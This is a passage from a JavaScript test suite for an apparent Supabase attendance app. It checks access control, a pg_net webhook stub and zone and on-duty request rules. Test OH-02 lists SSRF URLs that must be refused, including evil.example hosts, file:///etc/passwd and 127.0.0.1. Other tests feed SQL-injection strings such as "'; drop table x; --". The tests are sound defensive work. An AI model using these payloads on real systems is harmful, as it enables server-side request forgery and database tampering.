        replies.push(await at(w, T0, () => w.db.rpc(v, 'get_checkins', { p_from: DAY, p_to: DAY, ...(target ? { p_employee: target.id } : {}) })).catch(() => null));
        replies.push(await at(w, T0, () => w.db.rpc(v, 'get_history', { p_from: DAY, p_to: DAY, ...(target ? { p_person: target.id } : {}) })).catch(() => null));
      }
      for (const [fn, args] of [['get_corrections', { p_status: 'all' }], ['get_overtime', { p_status: 'all' }], ['get_holiday_work_requests', { p_status: 'all' }]]) {
        replies.push(await at(w, T0, () => w.db.rpc(v, fn, args)).catch(() => null));
      }
      const got = new Set(replies.flatMap(seen));
      for (const s of got) if (!allowed(v, s, w)) problems.push(`${v.profile.emp_code} sees ${s.profile.emp_code}`);
      if (v === w.sup) assert.ok(got.has(w.e1) && got.has(w.wfh), 'a supervisor sees their team (the scan is not empty by accident)');
      if (v === w.hr2) assert.equal(got.size, cast.length, 'HR sees everyone');
    }
    assert.deepEqual(problems, []);
    // The check-in reply: a supervisor's own position is not given back to them, nor an employee's.
    for (const v of [w.sup, w.e1]) {
      const r = await at(w, '2026-12-16T04:00:00Z', () => w.db.rpc(v, 'check_in', { p_lat: 13.0899999990, p_lng: 80.2799999990, p_accuracy: 8 }));
      assert.doesNotMatch(JSON.stringify(r), /9999999|"in_lat"/, `${v.profile.emp_code} gets no position back`);
    }
  });
});

// ---------- OH: the fast path for codes (Spec O14: pg_net posts to the Apps Script web app; THREAT_MODEL T-164 to T-168) ----------
// PGlite has no pg_net, so a stub `net` schema stands in for it: same http_post signature, and Supabase's grants (anon and
// authenticated may use the schema; PUBLIC may execute its functions, which is Postgres's default for any new function).
describe('OH: Spec O fast path (pg_net hook, set_mail_url)', { skip: SKIP }, () => {
  const T0 = '2026-12-16T04:30:00Z';
  const ID = 'AKfycbzQ7v2LmN8xR4tY6uI0oP3aS5dF7gH9jK1lZ2xC4vB6nM8qW0eR';  // made up, the real ID's shape
  const URL_OK = `https://script.google.com/macros/s/${ID}/exec`;
  const STUB_NET = `
    create schema if not exists net;
    create table if not exists net.calls (n serial, args jsonb);
    create table if not exists net.http_request_queue (id bigserial, url text, body bytea, headers jsonb);
    create table if not exists net._http_response (id bigint, status_code int, content text);
    create or replace function net.http_post(url text, body jsonb default '{}'::jsonb, params jsonb default '{}'::jsonb,
      headers jsonb default '{"Content-Type": "application/json"}'::jsonb, timeout_milliseconds int default 5000)
    returns bigint language plpgsql security definer as $$
    begin
      insert into net.calls (args) values (jsonb_build_object('url', url, 'body', body, 'params', params, 'headers', headers));
      return 1;
    end $$;
    create or replace function net.http_get(url text, params jsonb default '{}'::jsonb, headers jsonb default '{}'::jsonb,
      timeout_milliseconds int default 5000) returns bigint language sql as 'select 1::bigint';
    grant usage on schema net to anon, authenticated;
    grant all on all tables in schema net to anon, authenticated;
    grant execute on all functions in schema net to public, anon, authenticated;`;
  const landed = async (t, db) => (await db.sql(`select 1 from pg_proc where proname = 'set_mail_url'`)).length > 0
    || (t.todo('pending Spec O14 fast path: private.set_mail_url does not exist yet'), false);
  const setMailUrl = (db, url) => db.sql('select private.set_mail_url($1)', [url]);
  // Every row of every private table, as text: where the stored URL (or a leak) would be.
  const privateText = async (db) => {
    const tabs = await db.sql(`select c.relname as t from pg_class c where c.relnamespace = 'private'::regnamespace and c.relkind = 'r'`);
    const out = {};
    for (const { t } of tabs) out[t] = (await db.sql(`select coalesce(string_agg(to_jsonb(x)::text, ' '), '') as s from private.${t} x`))[0].s;
    return out;
  };
  const setup = async (t, withNet = true) => {
    const w = await world(t);
    if (!(await landed(t, w.db))) return null;
    if (withNet) await w.db.exec(STUB_NET);
    w.key = (await w.db.sql('select private.new_backup_key() as k'))[0].k;
    return w;
  };
  const calls = async (db) => (await db.sql('select args from net.calls order by n')).map((r) => r.args);

  test('OH-01 set_mail_url and the table holding the URL: owner only, never reachable by anon or authenticated, never backed up', async (t) => {
    const w = await setup(t, false);
    if (!w) return;
    for (const role of ['anon', 'authenticated']) {
      const fns = await w.db.sql(`select p.oid::regprocedure::text as f from pg_proc p
        where p.proname in ('set_mail_url') and has_function_privilege($1, p.oid, 'execute')`, [role]);
      assert.deepEqual(fns, [], `${role} may run set_mail_url`);
    }
    await setMailUrl(w.db, URL_OK);
    const holding = Object.entries(await privateText(w.db)).filter(([, s]) => s.includes(ID)).map(([k]) => k);
    assert.equal(holding.length, 1, `the URL is stored once, in a private table: ${holding}`);
    for (const role of ['anon', 'authenticated']) {
      const privs = await w.db.sql(`select privilege_type as p from information_schema.role_table_grants
        where table_schema = 'private' and table_name = $1 and grantee in ($2, 'PUBLIC')`, [holding[0], role]);
      assert.deepEqual(privs, [], `${role} has privileges on private.${holding[0]}`);
      assert.equal((await w.db.sql(`select has_table_privilege($1, 'private.${holding[0]}', 'select') as s`, [role]))[0].s, false);
    }
    const tables = (await w.db.sql('select private.backup_tables() as t'))[0].t;
    assert.ok(!JSON.stringify(tables).includes(holding[0]), `${holding[0]} is in backup_tables()`);
    // Nothing a caller can read gives it back: no public table, no reply of the RPCs that touch it.
    const pub = await w.db.sql(`select c.relname as t from pg_class c where c.relnamespace = 'public'::regnamespace and c.relkind = 'r'`);
    for (const { t: tab } of pub) {
      const s = (await w.db.sql(`select coalesce(string_agg(to_jsonb(x)::text, ' '), '') as s from public.${tab} x`))[0].s;
      assert.ok(!s.includes(ID), `public.${tab} holds the web app URL`);
    }
    const page = await w.db.rpc('anon', 'backup_page', { p_key: w.key, p_table: null, p_after: null, p_limit: 1 });
    assert.ok(!JSON.stringify(page).includes(ID), 'the backup manifest names the URL');
  });

  test('OH-02 SSRF: set_mail_url takes only https://script.google.com/macros/s/<20-200 of A-Za-z0-9_->/exec and keeps the old URL otherwise', async (t) => {
    const w = await setup(t, false);
    if (!w) return;
    await setMailUrl(w.db, URL_OK);
    const id19 = ID.slice(0, 19), id201 = ID.repeat(5).slice(0, 201);
    const bad = [
      '', `http://script.google.com/macros/s/${ID}/exec`, `https://script.google.com.evil.example/macros/s/${ID}/exec`,
      `https://evil.example/script.google.com/macros/s/${ID}/exec`, `https://script.google.com@evil.example/macros/s/${ID}/exec`,
      `https://user@script.google.com/macros/s/${ID}/exec`, `https://script.google.com:8443/macros/s/${ID}/exec`,
      `${URL_OK}?x=1`, `${URL_OK}#f`, `${URL_OK}/`, `${URL_OK}\n`, ` ${URL_OK}`, `${URL_OK} `, `https://script.google.com/macros/s/${ID}/dev`,
      `https://script.google.com/macros/s/${id19}/exec`, `https://script.google.com/macros/s/${id201}/exec`,
      `https://script.google.com/macros/s/${ID}%2F..%2Fx/exec`, `https://script.google.com/macros/s/../${ID}/exec`,
      `https://script.google.com/macros/s/${ID}/exec\nhttps://evil.example/`, `https://script.googleusercontent.com/macros/s/${ID}/exec`,
      `https://script.google.com/a/macros/example.com/s/${ID}/exec`, `https://\u0455cript.google.com/macros/s/${ID}/exec`,
      `https://script.google.com/macros/s/${ID.slice(0, 30)}.${ID.slice(31)}/exec`, `file:///etc/passwd`, `https://127.0.0.1/macros/s/${ID}/exec`,
    ];
    for (const u of bad) {
      await assert.rejects(setMailUrl(w.db, u), (e) => typeof e.message === 'string', `accepted ${JSON.stringify(u)}`);
    }
    const still = Object.values(await privateText(w.db)).join(' ');
    assert.ok(still.includes(URL_OK.replaceAll('/', '\\/')) || still.includes(URL_OK), 'a refused URL leaves the stored one');
    for (const u of [`https://script.google.com/macros/s/${ID.slice(0, 20)}/exec`, `https://script.google.com/macros/s/${'a_-9'.repeat(50)}/exec`]) await setMailUrl(w.db, u);
    await setMailUrl(w.db, null);  // null removes it: codes then wait for the minute trigger
    assert.ok(!Object.values(await privateText(w.db)).join(' ').includes('script.google.com'), 'null leaves no URL behind');
    // From the app (a signed-in caller who somehow reached it): refused, even if it could execute the function.
    await assert.rejects(w.db.query(w.hr, 'select private.set_mail_url($1)', [URL_OK]), /forbidden|permission denied/);
  });

  test('OH-03 the hook posts only to the stored URL, with no code, address or key, once per code; no URL, no post; the code still queues', async (t) => {
    const w = await setup(t);
    if (!w) return;
    // As on live once schema.sql has run: nobody but the owner may execute in net, and the hook (SECURITY DEFINER) still posts.
    await w.db.sql('revoke all on all functions in schema net from public, anon, authenticated');
    const z = await w.db.addZone({ by: w.hr, name: 'Alpha' });
    await w.db.withClock(T0, () => w.db.rpc(w.hr, 'zone_delete_start', { p_id: z.id }));
    assert.deepEqual(await calls(w.db), [], 'no URL set: no post');
    await setMailUrl(w.db, URL_OK);
    await w.db.withClock(T0, () => w.db.rpc(w.hr, 'zone_delete_start', { p_id: z.id }));
    const got = await calls(w.db);
    assert.equal(got.length, 1, `one post per code: ${JSON.stringify(got)}`);
    assert.equal(got[0].url, URL_OK);
    assert.ok(got[0].body == null || JSON.stringify(got[0].body) === '{}', `an empty body: ${JSON.stringify(got[0].body)}`);
    assert.ok(got[0].params == null || JSON.stringify(got[0].params) === '{}', `no query parameters: ${JSON.stringify(got[0].params)}`);
    const mails = await w.db.withClock(T0, () => w.db.rpc('anon', 'mail_take', { p_key: w.key }));
    assert.equal(mails.length, 1, 'the code is still queued for mail_take');
    const code = mails[0].body.match(/(?<!\d)(\d{6})(?!\d)/)[1];
    const sent = JSON.stringify(got);
    for (const [what, s] of [['code', code], ['address', w.hr.profile.email], ['key', w.key], ['zone name', 'Alpha'], ['p_key', 'p_key']]) {
      assert.ok(!sent.includes(s), `the request carries the ${what}`);
    }
    // Only the code path posts: no function but zone_delete_start (and a private helper it calls) names http_post.
    const naming = (await w.db.sql(`select n.nspname || '.' || p.proname as f from pg_proc p join pg_namespace n on n.oid = p.pronamespace
      where n.nspname in ('public', 'private') and p.prosrc ~ 'http_(post|get|delete)'`)).map((r) => r.f);
    assert.ok(naming.includes('public.zone_delete_start') || naming.some((f) => f.startsWith('private.')), `who posts: ${naming}`);
    assert.deepEqual(naming.filter((f) => f.startsWith('public.') && f !== 'public.zone_delete_start'), [], 'another RPC can post');
    for (const role of ['anon', 'authenticated']) {
      const exec = await w.db.sql(`select p.oid::regprocedure::text as f from pg_proc p where p.pronamespace = 'private'::regnamespace
        and p.prosrc ~ 'http_(post|get|delete)' and has_function_privilege($1, p.oid, 'execute')`, [role]);
      assert.deepEqual(exec, [], `${role} may run the hook helper directly`);
    }
  });

  // The PUBLIC-grant trap: revoking from anon and authenticated leaves PUBLIC's execute, which every role inherits. A database
  // where net exists before schema.sql runs (live: pg_net turned on, then schema.sql pasted) must end with none of it reachable.
  test('OH-04 nothing in schema net is reachable by anon or authenticated, even with Supabase\'s grants made before schema.sql', async (t) => {
    const probe = await world(t);
    if (!(await landed(t, probe.db))) return;
    const { PGlite } = await import('@electric-sql/pglite');
    const pg = await PGlite.create();
    t.after(() => pg.close());
    await pg.exec(readFileSync(new URL('../tests/db/supabase-shim.sql', import.meta.url), 'utf8'));
    await pg.exec(STUB_NET);
    await pg.exec(readFileSync(new URL('../supabase/schema.sql', import.meta.url), 'utf8'));
    for (const role of ['anon', 'authenticated']) {
      const fns = (await pg.query(`select p.oid::regprocedure::text as f from pg_proc p
        where p.pronamespace = 'net'::regnamespace and has_function_privilege($1, p.oid, 'execute')`, [role])).rows.map((r) => r.f);
      assert.deepEqual(fns, [], `${role} may execute in net (PUBLIC's default grant?)`);
      const tabs = (await pg.query(`select c.relname as t from pg_class c where c.relnamespace = 'net'::regnamespace and c.relkind = 'r'
        and (has_table_privilege($1, c.oid, 'select') or has_table_privilege($1, c.oid, 'insert') or has_table_privilege($1, c.oid, 'update')
          or has_table_privilege($1, c.oid, 'delete'))`, [role])).rows.map((r) => r.t);
      assert.deepEqual(tabs, [], `${role} may read or write net tables (the queue holds the URL, responses the script's reply)`);
    }
  });
});

// ---------- Spec Q2: my_zones, the employee's own zones (THREAT_MODEL 5.31, T-170) ----------
// Backend's tests/db/my_zones.test.js covers the lists per role. Here: who may call it at all, that it takes nothing a caller could
// aim at someone else, and that the answer carries nothing about any person (ids, emails, names, the zone's creator or scope).
describe('QZ: my_zones', { skip: SKIP }, () => {
  const exists = async (w) => (await w.db.sql(`select to_regprocedure('public.my_zones()') is not null as ok`))[0].ok;

  test('QZ-01 my_zones takes no argument, runs as definer with an empty search_path, and only a signed-in active person may call it', async (t) => {
    const w = await world(t);
    if (!(await exists(w))) return t.todo('pending Spec Q2: public.my_zones() is not in schema.sql yet');
    const [f] = await w.db.sql(`select p.pronargs, p.prosecdef, p.proconfig,
                                       has_function_privilege('anon', p.oid, 'execute') as anon,
                                       exists (select 1 from aclexplode(coalesce(p.proacl, acldefault('f', p.proowner))) a where a.grantee = 0) as public
                                  from pg_proc p where p.oid = 'public.my_zones()'::regprocedure`);
    assert.deepEqual(f, { pronargs: 0, prosecdef: true, proconfig: ['search_path=""'], anon: false, public: false });
    await denied(w.db.rpc('anon', 'my_zones'));
    await rejectsWith(w.db.rpc(w.stranger, 'my_zones'), 'not_registered');  // signed in with Google, no profile
    await rejectsWith(w.db.rpc(w.off, 'my_zones'), 'inactive');
  });

  test('QZ-02 the answer holds only zone names, centres and radii, and no person\'s id, email or name, nor any zone id, creator or scope', async (t) => {
    const w = await world(t);
    if (!(await exists(w))) return t.todo('pending Spec Q2');
    await w.db.addZone({ by: w.sup, name: 'Team yard', scope: 'team', lat: 13.2, lng: 80.2, radius_m: 300 });
    await w.db.addZone({ by: w.hr, name: 'Head office', ...HQ });
    const r = await w.db.rpc(w.e1, 'my_zones');
    const keys = (v, out = new Set()) => (v && typeof v === 'object' ? (Object.entries(v).forEach(([k, x]) => (Array.isArray(v) || out.add(k), keys(x, out))), out) : out);
    assert.deepEqual([...keys(r)].sort(), ['lat', 'lng', 'name', 'od', 'radius_m', 'zones']);
    assert.equal(r.od, null);
    assert.deepEqual(r.zones.map((z) => z.name).sort(), ['Head office', 'Team yard']);
    // Spec R2: with an approved OD today, od is only its window: no id, place, reason or decider.
    await w.db.sql(`insert into public.od_requests (employee_id, att_date, place, reason, status, requested_by, decided_by, decided_at, from_min, to_min)
      values ($1, private.today(), 'Secret site', 'Secret reason', 'approved', $1, $2, now(), 660, 900)`, [w.e1.id, w.hr.id]);
    const withOd = await w.db.rpc(w.e1, 'my_zones');
    assert.deepEqual([...keys(withOd)].sort(), ['from', 'lat', 'lng', 'name', 'od', 'radius_m', 'to', 'zones']);
    assert.deepEqual(withOd.od, { from: '11:00', to: '15:00' });
    assert.ok(!/Secret/.test(JSON.stringify(withOd)), "the OD's place or reason leaked");
    assert.equal((await w.db.rpc(w.e2, 'my_zones')).od, null, "another person's OD");
    const text = JSON.stringify(r) + JSON.stringify(withOd);
    const people = await w.db.sql('select id::text, coalesce(user_id::text, \'\') as uid, email, full_name from public.profiles');
    for (const p of people) for (const v of [p.id, p.uid, p.email, p.full_name].filter(Boolean)) assert.ok(!text.includes(v), `a person's ${v} leaked`);
  });
});

// ---------- RZ: Spec R1, zones for chosen people (THREAT_MODEL T-173..T-177) ----------
describe('RZ: zones for chosen people (Spec R1)', { skip: SKIP }, () => {
  // check_in is closed on Sundays and after 18:30, so the clock starts on a Wednesday at 10:00 India time (as in Z).
  let realNow;
  beforeEach(() => {
    realNow = Date.now;
    const offset = Date.parse('2026-12-16T04:30:00Z') - realNow();
    Date.now = () => realNow() + offset;
  });
  afterEach(() => { Date.now = realNow; });
  const at = (p) => ({ p_lat: p.lat, p_lng: p.lng, p_accuracy: 10 });
  const site = north(HQ, 5000);
  const zone = (w, who, p) => w.db.rpc(who, 'upsert_zone', { p: { lat: site.lat, lng: site.lng, ...p } });
  const state = async (db) => ({
    zones: await db.sql('select id, name, scope, kind, active, created_by from public.zones order by id'),
    people: await db.sql('select zone_id, person_id from public.zone_people order by zone_id, person_id'),
    audit: await db.sql(`select count(*)::int as n from public.attendance_audit where action = 'zone_change'`),
  });
  const zonesFor = async (db, who) => (await db.sql('select name from private.zones_for($1) order by name', [who.id])).map((r) => r.name);

  test("RZ-01 upsert_zone: a supervisor never reaches past their team, nobody changes a zone's kind, bad lists are refused, and nothing is written", async (t) => {
    const w = await world(t);
    const hrZone = await zone(w, w.hr, { name: 'HR chosen', scope: 'people', people: [w.e1.id] });
    const supTeam = await zone(w, w.sup, { name: 'Sam yard' });
    const sup2Zone = await zone(w, w.sup2, { name: 'Sia chosen', scope: 'people', people: [w.e4.id] });
    const inactiveMember = await w.db.addProfile({ supervisor_id: w.sup.id, active: false });
    const before = await state(w.db);
    const forbidden = [
      [w.sup, { name: 'x', scope: 'people', people: [w.e4.id] }],              // another team's person
      [w.sup, { name: 'x', scope: 'people', people: [w.e1.id, w.e4.id] }],     // one of them is
      [w.sup, { name: 'x', scope: 'people', people: [w.hr.id] }],
      [w.sup, { name: 'x', scope: 'people', people: [w.sup.id] }],             // a supervisor is not on their own team
      [w.sup, { name: 'x', scope: 'people', people: [randomUUID()] }],         // unknown id: forbidden before invalid, so ids cannot be probed
      [w.sup, { name: 'x', scope: 'people', people: Array.from({ length: 2000 }, () => randomUUID()) }],
      [w.sup, { name: 'x', scope: 'everyone' }],
      [w.sup, { id: supTeam.id, scope: 'everyone' }],                          // switching kind
      [w.sup, { id: supTeam.id, scope: 'people', people: [w.e4.id] }],
      [w.sup, { id: hrZone.id, people: [w.e2.id] }],                           // HR's zone
      [w.sup, { id: hrZone.id, name: 'Mine' }],
      [w.sup, { id: sup2Zone.id, people: [w.e1.id] }],                         // another supervisor's zone
      [w.sup2, { id: supTeam.id, scope: 'people', people: [w.e4.id] }],
      [w.hr, { id: supTeam.id, scope: 'people', people: [w.e4.id] }],          // HR too: a team zone's people are its maker's team
      [w.hr, { id: hrZone.id, scope: 'team' }],
      [w.hr, { name: 'x', scope: 'team' }],
      [w.hr, { id: hrZone.id, scope: null }],
      [w.e1, { name: 'x', scope: 'people', people: [w.e1.id] }],
      [w.free, { name: 'x', scope: 'people', people: [w.free.id] }],
    ];
    for (const [who, p] of forbidden) await rejectsWith(zone(w, who, p), 'forbidden');
    const invalid = [
      [w.sup, { name: 'x', scope: 'people' }],                                 // a new 'people' zone names its people
      [w.sup, { id: supTeam.id, scope: 'people' }],                            // so does a switch to one
      [w.sup, { name: 'x', scope: 'people', people: [] }],
      [w.sup, { name: 'x', scope: 'people', people: [w.e1.id, w.e1.id] }],
      [w.sup, { name: 'x', scope: 'people', people: [inactiveMember.id] }],
      [w.sup, { name: 'x', scope: 'people', people: [w.off.id] }],
      [w.sup, { name: 'x', scope: 'people', people: w.e1.id }],                // not an array
      [w.sup, { name: 'x', scope: 'people', people: { 0: w.e1.id } }],
      [w.sup, { name: 'x', people: [w.e1.id] }],                               // people with the team scope
      [w.hr, { id: hrZone.id, scope: 'everyone', people: [w.e1.id] }],
      [w.hr, { name: 'x', scope: 'people', people: [w.e1.id, null] }],
      [w.hr, { name: 'x', scope: 'people', people: Array.from({ length: 2000 }, () => randomUUID()) }],
    ];
    for (const [who, p] of invalid) await rejectsWith(zone(w, who, p), 'invalid_input');
    // Not a uuid: the cast's data exception becomes invalid_input in upsert_zone's handler, so no Postgres text goes back.
    for (const people of [['not-a-uuid'], [5], [w.e1.id.slice(0, 35)], [w.e1.id + "'; drop table x; --"]]) {
      await rejectsWith(zone(w, w.sup, { name: 'x', scope: 'people', people }), 'invalid_input');
    }
    assert.deepEqual(await state(w.db), before, 'no refused call wrote a zone, a chosen person or an audit row');
    // A key the function does not know is ignored: the kind stays.
    await zone(w, w.hr, { id: supTeam.id, kind: 'hr', name: 'Sam yard' });
    assert.equal((await w.db.sql('select kind from public.zones where id = $1', [supTeam.id]))[0].kind, 'team');
  });

  test('RZ-02 zone_people: RLS on, no policy, no grant; no role reads or writes it directly, and its helper is not callable', async (t) => {
    const w = await world(t);
    const z = await zone(w, w.hr, { name: 'HR chosen', scope: 'people', people: [w.e1.id] });
    const [c] = await w.db.sql(`select c.relrowsecurity as rls,
        (select count(*)::int from pg_policies p where p.schemaname = 'public' and p.tablename = 'zone_people') as policies,
        has_table_privilege('anon', c.oid, 'SELECT,INSERT,UPDATE,DELETE,TRUNCATE,REFERENCES,TRIGGER') as anon,
        has_table_privilege('authenticated', c.oid, 'SELECT,INSERT,UPDATE,DELETE,TRUNCATE,REFERENCES,TRIGGER') as authed
      from pg_class c where c.oid = 'public.zone_people'::regclass`);
    assert.deepEqual(c, { rls: true, policies: 0, anon: false, authed: false });
    const qs = ['select * from public.zone_people', `insert into public.zone_people (zone_id, person_id) values (${z.id}, '${w.e2.id}')`,
      `update public.zone_people set person_id = '${w.e2.id}' where zone_id = ${z.id}`, ['delete', `from public.zone_people where zone_id = ${z.id}`].join(' '),
      `select private.zone_people_of(${z.id})`];
    for (const who of ['anon', w.e1, w.sup, w.hr]) for (const q of qs) await denied(w.db.query(who, q));
    assert.deepEqual((await w.db.sql('select person_id from public.zone_people')).map((r) => r.person_id), [w.e1.id]);
  });

  test("RZ-03 get_zones: the chosen people go only to who may edit the zone; a supervisor never sees HR's or another team's lists", async (t) => {
    const w = await world(t);
    const hz = await zone(w, w.hr, { name: 'HR chosen', scope: 'people', people: [w.e4.id, w.e1.id] });
    const sz = await zone(w, w.sup, { name: 'Sam chosen', scope: 'people', people: [w.e1.id] });
    const s2z = await zone(w, w.sup2, { name: 'Sia chosen', scope: 'people', people: [w.e4.id] });
    await zone(w, w.hr, { name: 'Everyone site' });
    const byId = (list) => Object.fromEntries(list.map((z) => [z.id, z]));
    const hr = byId(await w.db.rpc(w.hr, 'get_zones'));
    assert.deepEqual(hr[hz.id].people.sort(), [w.e1.id, w.e4.id].sort());
    assert.deepEqual(hr[sz.id].people, [w.e1.id]);
    assert.deepEqual(hr[s2z.id].people, [w.e4.id]);
    const supList = await w.db.rpc(w.sup, 'get_zones');
    const sup = byId(supList);
    assert.deepEqual(sup[sz.id].people, [w.e1.id]);
    assert.equal(sup[hz.id], undefined, "HR's chosen-people zone is not listed for a supervisor");
    assert.equal(sup[s2z.id], undefined);
    for (const z of supList) if ('people' in z) assert.equal(z.created_by, w.sup.id, `${z.name}: people shown to someone who cannot edit it`);
    assert.ok(!JSON.stringify(supList).includes(w.e4.id), "another team's person is named in a supervisor's answer");
    for (const who of [w.e1, w.e4, w.wfh]) await rejectsWith(w.db.rpc(who, 'get_zones'), 'forbidden');
  });

  test('RZ-04 check-in and Show my zones use one list: a chosen zone counts only for its people, and a team one only while the team and its supervisor last', async (t) => {
    const w = await world(t);
    await zone(w, w.sup, { name: 'Sam chosen', scope: 'people', people: [w.e1.id] });
    await w.db.rpc(w.hr, 'upsert_zone', { p: { name: 'HR chosen', lat: north(HQ, 9000).lat, lng: HQ.lng, scope: 'people', people: [w.e4.id] } });
    await w.db.addZone({ by: w.hr, name: 'Head office', ...HQ });  // with no zone at all, check-in is allowed anywhere
    const names = async (who) => (await w.db.rpc(who, 'my_zones')).zones.map((z) => z.name).sort();
    assert.deepEqual(await names(w.e1), ['Head office', 'Sam chosen']);
    assert.deepEqual(await names(w.e2), ['Head office'], 'same team, not chosen');
    assert.deepEqual(await names(w.e4), ['HR chosen', 'Head office']);
    assert.deepEqual(await names(w.sup), ['Head office'], "a supervisor's own zone never applies to them");
    await rejectsWith(w.db.rpc(w.e2, 'check_in', at(site)), 'out_of_zone');
    assert.equal((await w.db.rpc(w.e1, 'check_in', at(site))).zone_name, 'Sam chosen');
    for (const who of [w.e1, w.e2, w.e4]) assert.deepEqual(await zonesFor(w.db, who), await names(who), 'my_zones and zones_for agree');
    await w.db.sql('update public.profiles set supervisor_id = $1 where id = $2', [w.sup2.id, w.e1.id]);
    assert.deepEqual(await zonesFor(w.db, w.e1), ['Head office'], 'moved to another team: the old supervisor\'s chosen zone stops');
    await w.db.sql('update public.profiles set supervisor_id = $1 where id = $2', [w.sup.id, w.e1.id]);
    assert.deepEqual(await zonesFor(w.db, w.e1), ['Head office', 'Sam chosen']);
    await w.db.sql('update public.profiles set active = false where id = $1', [w.sup.id]);
    assert.deepEqual(await zonesFor(w.db, w.e1), ['Head office'], 'an inactive supervisor\'s zones stop');
    await w.db.sql('update public.profiles set active = true, role = \'employee\' where id = $1', [w.sup.id]);
    assert.deepEqual(await zonesFor(w.db, w.e1), ['Head office'], 'so do a demoted one\'s');
    assert.ok(!JSON.stringify(await w.db.rpc(w.e4, 'my_zones')).includes(w.e4.id), 'my_zones names no person');
  });

  test('RZ-05 a change of who a zone is for is audited by id, once; a no-op writes nothing; no name or email goes in', async (t) => {
    const w = await world(t);
    const z = await zone(w, w.sup, { name: 'Sam chosen', scope: 'people', people: [w.e1.id] });
    const rows = () => w.db.sql(`select old_value, new_value from public.attendance_audit where action = 'zone_change' and changed_by = $1 order by id`, [w.sup.id]);
    const n0 = (await rows()).length;
    await zone(w, w.sup, { id: z.id, people: [w.e1.id, w.e2.id] });
    const after = await rows();
    assert.equal(after.length, n0 + 1);
    const last = after.at(-1);
    assert.deepEqual(JSON.parse(last.old_value).people, [w.e1.id]);
    assert.deepEqual(JSON.parse(last.new_value).changed.people.sort(), [w.e1.id, w.e2.id].sort());
    for (const v of [w.e1.profile.full_name, w.e2.profile.full_name, w.e1.profile.email, w.e2.profile.email]) {
      assert.ok(!(last.old_value + last.new_value).includes(v), `${v} in the audit`);
    }
    await zone(w, w.sup, { id: z.id, people: [w.e2.id, w.e1.id] });  // the same list in another order
    await zone(w, w.sup, { id: z.id, scope: 'people' });
    assert.equal((await rows()).length, n0 + 1, 'a no-op writes no audit row');
  });
});

// ---------- RO: Spec R2, OD with a time window (THREAT_MODEL T-178..T-180) ----------
describe('RO: OD with a time window (Spec R2)', { skip: SKIP }, () => {
  const D = '2026-12-16';  // a Wednesday; every call runs on a pinned India clock
  const T = (hm, day = D) => new Date(`${day}T${hm.length === 5 ? hm + ':00' : hm}+05:30`).toISOString();
  const call = (w, who, name, args, hm = '09:00', day = D) => w.db.withClock(T(hm, day), () => w.db.rpc(who, name, args));
  const ask = (w, who, p, hm = '09:00') => call(w, who, 'request_od', { p: { att_date: D, place: 'Site B', reason: 'Pour', from: '11:00', to: '15:00', ...p } }, hm);
  const od = (w, who, { status = 'approved', from = 660, to = 900, day = D } = {}) => w.db.sql(`insert into public.od_requests
      (employee_id, att_date, place, reason, status, requested_by, decided_by, decided_at, from_min, to_min)
    values ($1, $2, 'Site B', 'Pour', $3, $1, $4, case when $4::uuid is null then null else now() end, $5, $6)`,
    [who.id, day, status, status === 'pending' ? null : who.id === w.hr.id ? w.hr2.id : w.hr.id, from, to]);
  const SITE = north(HQ, 5000);
  const pos = (p) => ({ p_lat: p.lat, p_lng: p.lng, p_accuracy: 20 });
  const ods = (w) => w.db.sql('select employee_id, att_date::text, from_min, to_min, status from public.od_requests order by id');
  const iso = (x) => (x == null ? null : new Date(x).toISOString());
  const checkOut = async (w, who) => iso((await w.db.sql('select check_out from public.checkins where employee_id = $1', [who.id]))[0]?.check_out);

  test('RO-01 request_od: hostile times, types and sizes are invalid_input; nobody asks for another team or a stranger; nothing is written', async (t) => {
    const w = await world(t);
    const big = '1'.repeat(10000);
    for (const bad of [{ from: '11:00\n' }, { from: ' 11:00' }, { to: '15:00 ' }, { from: '11:00;' }, { from: "11:00' or '1'='1" },
      { from: '１１:00' }, { from: '-1:00' }, { from: '11:-1' }, { from: '23:59', to: '00:00' }, { to: '18:30:01' }, { to: '18:31' },
      { to: '23:59' }, { from: big }, { to: big }, { from: { h: 11 } }, { to: ['15:00'] }, { from: true }, { from: '' }]) {
      await rejectsWith(ask(w, w.e1, bad), 'invalid_input');
    }
    await rejectsWith(ask(w, w.e1, { employee_id: w.e2.id }), 'forbidden');    // an employee for a colleague
    await rejectsWith(ask(w, w.sup, { employee_id: w.e4.id }), 'forbidden');   // a supervisor for another team
    await rejectsWith(ask(w, w.sup2, { employee_id: w.e1.id }), 'forbidden');
    await denied(call(w, 'anon', 'request_od', { p: { att_date: D, place: 'x', reason: 'y', from: '11:00', to: '15:00' } }));
    assert.deepEqual(await ods(w), []);
    assert.equal((await ask(w, w.e1, { to: '18:30' })).to, '18:30', 'the last allowed end');
  });

  test('RO-02 decide_od is HR only and never their own; an approved window is frozen; the table is reached only through the RPCs', async (t) => {
    const w = await world(t);
    const mine = await ask(w, w.e1, {});
    const hrs = await ask(w, w.hr, {});
    const hr2s = await ask(w, w.hr2, {});
    for (const who of [w.sup, w.sup2, w.e1, w.e2, w.free]) await rejectsWith(call(w, who, 'decide_od', { p_id: mine.id, p_approve: true }), 'forbidden');
    await rejectsWith(call(w, w.hr, 'decide_od', { p_id: hrs.id, p_approve: true }), 'forbidden');
    await rejectsWith(call(w, w.hr2, 'decide_od', { p_id: hr2s.id, p_approve: false }), 'forbidden');
    await denied(call(w, 'anon', 'decide_od', { p_id: mine.id, p_approve: true }));
    assert.deepEqual((await ods(w)).map((r) => r.status), ['pending', 'pending', 'pending']);
    assert.equal((await call(w, w.hr2, 'decide_od', { p_id: hrs.id, p_approve: true })).status, 'approved', "HR decides another HR's");
    assert.equal((await call(w, w.hr, 'decide_od', { p_id: mine.id, p_approve: true })).status, 'approved');
    const frozen = await ods(w);
    await rejectsWith(ask(w, w.e1, { from: '08:00', to: '18:30' }), 'overlap');  // no second, wider window for the day
    await rejectsWith(call(w, w.hr2, 'decide_od', { p_id: mine.id, p_approve: false }), 'already_decided');
    for (const who of ['anon', w.e1, w.sup, w.hr]) {
      for (const q of ['select * from public.od_requests', `update public.od_requests set to_min = 1110 where id = ${mine.id}`,
        `insert into public.od_requests (employee_id, att_date, place, reason, requested_by, from_min, to_min) values ('${w.e1.id}', '${D}', 'x', 'y', '${w.e1.id}', 0, 1110)`,
        ['delete', `from public.od_requests where id = ${mine.id}`].join(' ')]) await denied(w.db.query(who, q));
    }
    assert.deepEqual(await ods(w), frozen);
  });

  test("RO-03 only one's own approved OD, today, inside its window, lifts the zone rule; after it the day ends at the OD end at the earliest and 18:30 at the latest", async (t) => {
    const w = await world(t);
